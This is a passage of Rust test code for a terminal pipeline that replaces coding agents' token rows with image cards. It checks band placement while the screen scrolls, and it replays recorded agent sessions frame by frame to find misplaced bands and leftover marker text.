fn a_dashboard_of_four_taller_than_the_screen_shows_the_rows_in_view() {
    for s in &STYLES {
        // Four tiles are one block of 41 rows, as the recorded sessions'.
        let (block, over) = s.block("c0ffee", 41);
        for rows in [24u16, 42] {
            let mut lab = Session::new(rows, 120, 41, true, false);
            let head = over + 3;
            let mut all = vec![s.text("Here is the dashboard."); 3];
            all.extend(block.clone());
            // Typed a row at a time, the conversation scrolling up.
            for n in 1..=41u16 + head {
                let lines = &all[..usize::from(n).min(all.len())];
                let top = i32::from(rows) - 6 - i32::from(n);
                lab.pipe.feed(&s.screen(rows, top.min(0), lines), lab.now);
                lab.now += Duration::from_millis(40);
                let out = lab.pipe.frame(&mut lab.deck, lab.now);
                lab.seen.process(&out);
                sound(lab.pipe.shown().unwrap());
            }
            let top = i32::from(rows) - 6 - i32::from(41 + head);
            let bands = lab.show(&s.screen(rows, top.min(0), &all));
            let first = top.min(0) + i32::from(head);
            let cut = u16::try_from((-first).max(0)).unwrap();
            let from = u16::try_from(first.max(0)).unwrap();
            // Its last rows are in view, whatever has scrolled away.
            let want = [(from, s.col, 41 - cut, cut, 56)];
            let within = from + 41 - cut <= rows;
            assert!(within, "{} {rows}: the test's own numbers", s.name);
            assert_eq!(bands, want, "{} {rows} rows", s.name);
        }
    }
}

#[test]
fn four_cards_in_one_reply_are_four_bands() {
    for s in &STYLES {
        let mut all = Vec::new();
        let mut want = Vec::new();
        for id in ["c0ffee", "aa0001", "aa0002", "aa0003"] {
            let (block, over) = s.block(id, 5);
            all.push(s.text("A chart."));
            let y = u16::try_from(all.len()).unwrap() + over;
            want.push((y, s.col, 5, 0, 56));
            all.extend(block);
        }
        let mut lab = Session::new(42, 100, 5, true, false);
        assert_eq!(lab.show(&s.screen(42, 0, &all)), want, "{}", s.name);
    }
}

// Recorded sessions through the whole pipe. The recordings are not in the
// repository; the excerpts above are theirs.

/// What a recording holds: a size, or a read of the agent's output.
enum Event {
    Size(u16, u16),
    Out(Vec<u8>),
}

/// A recording: a folder with `h.bin`, `h.idx` and `size.log`, or a `.rec`
/// file of `<dcI` records.
fn recording(path: &std::path::Path) -> Vec<(f64, Event)> {
    let mut out = Vec::new();
    if path.is_dir() {
        let bytes = std::fs::read(path.join("h.bin")).unwrap();
        let text = |n: &str| std::fs::read_to_string(path.join(n)).unwrap();
        if let Some(line) = text("size.log").lines().next() {
            let n: Vec<f64> = line.split(' ').map(|n| n.parse().unwrap()).collect();
            out.push((n[0], Event::Size(to_u16(n[1]), to_u16(n[2]))));
        }
        for line in text("h.idx").lines() {
            let mut p = line.split(' ');
            let t: f64 = p.next().unwrap().parse().unwrap();
            let at = p.next().unwrap();
            if at == "SIZE" {
                let hex = u32::from_str_radix(p.next().unwrap(), 16).unwrap();
                let hex = hex.to_be_bytes();
                let (rows, cols) = (
                    u16::from_le_bytes([hex[0], hex[1]]),
                    u16::from_le_bytes([hex[2], hex[3]]),
                );
                out.push((t, Event::Size(rows, cols)));
                continue;
            }
            let at: usize = at.parse().unwrap();
            let n: usize = p.next().unwrap().parse().unwrap();
            out.push((t, Event::Out(bytes[at..at + n].to_vec())));
        }
    } else {
        let bytes = std::fs::read(path).unwrap();
        let mut rest = &bytes[..];
        while rest.len() >= 13 {
            let t = f64::from_le_bytes(rest[..8].try_into().unwrap());
            let n = u32::from_le_bytes(rest[9..13].try_into().unwrap()) as usize;
            let data = &rest[13..13 + n];
            match rest[8] {
                b'o' => out.push((t, Event::Out(data.to_vec()))),
                b'r' => out.push((
                    t,
                    Event::Size(
                        u16::from_le_bytes([data[0], data[1]]),
                        u16::from_le_bytes([data[2], data[3]]),
                    ),
                )),
                _ => {}
            }
            rest = &rest[13 + n..];
        }
    }
    out.sort_by(|a, b| a.0.total_cmp(&b.0));
    let first = out.iter().position(|(_, e)| matches!(e, Event::Size(..)));
    out.drain(..first.unwrap());
    out
}

fn to_u16(n: f64) -> u16 {
    #[allow(clippy::cast_possible_truncation, clippy::cast_sign_loss)]
    let n = n as u16;
    n
}

/// Every card of a recording, 56 columns wide, or none of them.
struct Cards {
    known: bool,
    rows: u16,
    asked: Vec<String>,
    told: std::collections::BTreeSet<CardId>,
}

impl Cards {
    fn of(rows: u16, known: bool) -> Self {
        Self {
            known,
            rows,
            asked: Vec::new(),
            told: std::collections::BTreeSet::new(),
        }
    }
}

impl Art for Cards {
    fn png(&mut self, _: CardId, _: u8, _: u16, _: u16) -> Option<Vec<u8>> {
        Some(b"png".to_vec())
    }
    fn size(&mut self, _: CardId) -> Option<(u16, u16)> {
        Some((56, self.rows))
    }
}

impl Deck for Cards {
    fn card(&mut self, id: &str) -> Option<Card> {
        if !self.asked.iter().any(|a| a == id) {
            self.asked.push(id.into());
        }
        (self.known && block::is_card_id(id)).then(|| Card {
            id: image(id),
            cols: 56,
            rows: self.rows,
        })
    }
    fn missing(&mut self) -> bool {
        !self.known
    }
    fn fresh(&mut self) -> Vec<CardId> {
        if !self.known {
            return Vec::new();
        }
        let new: Vec<CardId> = self.asked.drain(..).map(|id| image(&id)).collect();
        new.into_iter().filter(|id| self.told.insert(*id)).collect()
    }
}

/// Every place a token stands on a terminal fed the agent's own bytes: its
/// row, column and card row, left of `edge`.
fn truth(direct: &vt100::Parser, edge: usize, rows: u16) -> Vec<(u16, u16, u16)> {
    let (h, w) = direct.screen().size();
    let mut out = Vec::new();
    for y in 0..h {
        let line: Vec<char> = (0..w)
            .map(|x| {
                let text = direct.screen().cell(y, x).map_or("", vt100::Cell::contents);
                text.chars().next().unwrap_or(' ')
            })
            .collect();
        let left = &line[..edge.min(line.len())];
        for t in block::find(left) {
            // The recordings' first rows hold a title: no block rows.
            let alone = left[t.col + 19..].iter().all(|c| *c == ' ');
            if t.rows == rows && (alone || edge == usize::MAX) {
                out.push((y, u16::try_from(t.col).unwrap(), t.row - 1));
            }
        }
    }
    out
}

/// What went wrong in one recording, by kind, with the first few places.
#[derive(Default)]
struct Faults(
    std::collections::BTreeMap<&'static str, (usize, Vec<String>)>,
    std::collections::BTreeMap<&'static str, usize>,
);

impl Faults {
    fn count(&mut self, what: &'static str, n: usize) {
        *self.1.entry(what).or_default() += n;
    }

    fn add(&mut self, kind: &'static str, what: impl FnOnce() -> String) {
        let (n, first) = self.0.entry(kind).or_default();
        *n += 1;
        if first.len() < 4 {
            first.push(what());
        }
    }
}

/// The rows of the recording's card.
fn card_rows(events: &[(f64, Event)]) -> u16 {
    let all: Vec<u8> = events
        .iter()
        .filter_map(|(_, e)| match e {
            Event::Out(b) => Some(b.clone()),
            Event::Size(..) => None,
        })
        .flatten()
        .collect();
    let text = String::from_utf8_lossy(&all).into_owned();
    // `01/41]` stands after the id, and Claude and Codex move there.
    text.match_indices("01/")
        .find_map(|(at, _)| {
            let (n, close) = text.get(at + 3..at + 6)?.split_at_checked(2)?;
            n.parse().ok().filter(|_| close == "]")
        })
        .unwrap()
}

/// Each row of a card on a settled frame against the tokens it stands for.
fn place_by_place(
    f: &Frame,
    edge: u16,
    mut want: Vec<(u16, u16, u16)>,
    total: u16,
    now: Duration,
    faults: &mut Faults,
) {
    let mut drawn: Vec<(u16, u16, u16)> = f
        .bands
        .iter()
        .flat_map(|b| (0..b.rows).map(|n| (b.row + n, b.col, b.first + n)))
        .collect();
    drawn.sort_unstable();
    want.sort_unstable();
    let (cut, whole) = match (want.first(), want.last()) {
        (Some(a), Some(z)) => (a.2 > 0 || z.2 + 1 < total, true),
        _ => (false, false),
    };
    faults.count("settled with a card", usize::from(whole));
    faults.count("settled with a cut card", usize::from(cut));
    faults.count("token rows compared", want.len());
    for missing in want.iter().filter(|w| !drawn.contains(w)) {
        faults.add("a token with no band", || {
            format!("{now:?} row, column, card row {missing:?}")
        });
    }
    for extra in drawn.iter().filter(|d| !want.contains(d)) {
        faults.add("a band with no token", || format!("{now:?} {extra:?}"));
    }
    for b in f.bands.iter().filter(|b| b.cols < 56.min(edge - b.col)) {
        faults.add("a narrow band", || {
            format!("{now:?} {b:?} of {} columns", f.cols)
        });
    }
    for b in f.bands.iter().filter(|b| b.step != b.steps) {
        faults.add("a band not settled", || format!("{now:?} {b:?}"));
    }
}

/// The session in `events` stepped frame by frame; `cut` forces a frame
/// every so many bytes.
fn step(events: &[(f64, Event)], known: bool, panel: bool, cut: usize) -> (usize, usize, Faults) {
    let total = card_rows(events);
    let Event::Size(rows, cols) = events[0].1 else {
        panic!("a size first")
    };
    let mut deck = Cards {
        known,
        rows: total,
        asked: Vec::new(),
        told: std::collections::BTreeSet::new(),
    };
    let panel = panel.then_some((120, 42));
    let sink = Box::new(Placeholder::new(true, 8));
    let mut pipe = Pipe::new((rows, cols), Facts::default(), sink, panel);
    pipe.scene.entrance(Some((10, 50)), 8);
    let mut direct = vt100::Parser::new(rows, cols, 0);
    let mut seen = vt100::Parser::new(rows, cols, 0);
    seen.process(&pipe.enter());
    let mut faults = Faults::default();
    let (mut frames, mut settled) = (0, 0);
    let t0 = events[0].0;
    let at = |t: f64| Duration::from_secs_f64((t - t0).max(0.0));
    for (n, (t, event)) in events.iter().enumerate().skip(1) {
        let now = at(*t);
        let later = events
            .get(n + 1)
            .map_or(now + Duration::from_secs(9), |e| at(e.0));
        match event {
            Event::Size(rows, cols) => {
                pipe.resize(*rows, *cols, now);
                direct.screen_mut().set_size(*rows, *cols);
                seen = vt100::Parser::new(*rows, *cols, 0);
            }
            Event::Out(bytes) => {
                for piece in bytes.chunks(if cut == 0 { bytes.len().max(1) } else { cut }) {
                    pipe.feed(piece, now);
                    direct.process(piece);
                    if cut > 0 {
                        let out = pipe.frame(&mut deck, now);
                        seen.process(&out);
                        frames += 1;
                        check(&pipe, (&seen, &direct), total, now, &mut faults);
                    }
                }
            }
        }
        let mut turns = 0;
        while let Some(due) = pipe.due().map(|d| d.max(now)).filter(|d| *d < later) {
            let out = pipe.frame(&mut deck, due);
            seen.process(&out);
            frames += 1;
            check(&pipe, (&seen, &direct), total, due, &mut faults);
            turns += 1;
            if turns > 500 {
                faults.add("a frame due again and again", || format!("at {due:?}"));
                break;
            }
        }
        if later.saturating_sub(now) < Duration::from_millis(600) {
            continue;
        }
        let Some(f) = pipe.shown().filter(|f| !f.held) else {
            faults.add("held though nothing came for 600 ms", || format!("{now:?}"));
            continue;
        };
        settled += 1;
        let edge = match panel {
            Some((above, takes)) if f.cols > above => f.cols - takes,
            _ => f.cols,
        };
        let want = truth(&direct, usize::from(edge), total);
        let want = if known { want } else { Vec::new() };
        place_by_place(f, edge, want, total, now, &mut faults);
    }
    (frames, settled, faults)
}

/// One frame and the terminal that shows it.
fn check(
    pipe: &Pipe,
    (seen, direct): (&vt100::Parser, &vt100::Parser),
    rows: u16,
    now: Duration,
    faults: &mut Faults,
) {
    let Some(f) = pipe.shown() else { return };
    faults.count("held frames", usize::from(f.held));
    faults.count("frames with a band", usize::from(!f.bands.is_empty()));
    let on = truth(direct, usize::MAX, rows);
    faults.count(
        "frames with a token on the agent's screen",
        usize::from(!on.is_empty()),
    );
    faults.count("most rows of it", 0);
    let most = faults.1.entry("most rows of it").or_default();
    *most = on.len().max(*most);
    for y in 0..f.rows {
        let t = text(f, y);
        if marker(&t) {
            faults.add("marker text in a frame", || {
                format!("{now:?} row {y}: {t:?}")
            });
        }
        if t.contains("```t") {
            faults.add("a fence in a frame", || format!("{now:?} row {y}: {t:?}"));
        }
        if t.trim() == "tiles" {
            faults.add("Claude's label in a frame", || format!("{now:?} row {y}"));
        }
    }
    let shown = seen.screen().contents();
    if let Some(line) = shown.lines().find(|l| marker(l)) {
        faults.add("marker text on the terminal", || {
            format!("{now:?} {line:?}")
        });
    }
    if std::panic::catch_unwind(|| sound(f)).is_err() {
        faults.add("an invariant", || format!("{now:?}"));
    }
}

#[test]
#[ignore = "recordings are not in the repository: TILES_FRAME_REC=<paths, : between>"]
fn recorded_sessions_show_no_marker_text_and_every_band_in_its_place() {
    let paths = std::env::var("TILES_FRAME_REC").expect("paths");
    let mut bad = 0;
    for path in paths.split(':') {
        let events = recording(std::path::Path::new(path));
        let panel = path.contains("opencode") || std::path::Path::new(path).extension().is_some();
        for (known, cut) in [(true, 0), (true, 211), (false, 0), (false, 211)] {
            let (frames, settled, faults) = step(&events, known, panel, cut);
            let name: Vec<_> = path.rsplit('/').take(2).collect();
            println!("{name:?} known {known} cut {cut}: {frames} frames, {settled} settled");
            println!("  {:?}", faults.1);
            for (kind, (n, first)) in &faults.0 {
                bad += 1;
                println!("  {kind}: {n}");
                for f in first {
                    println!("    {f}");
                }
            }
        }
    }
    assert_eq!(bad, 0);
}
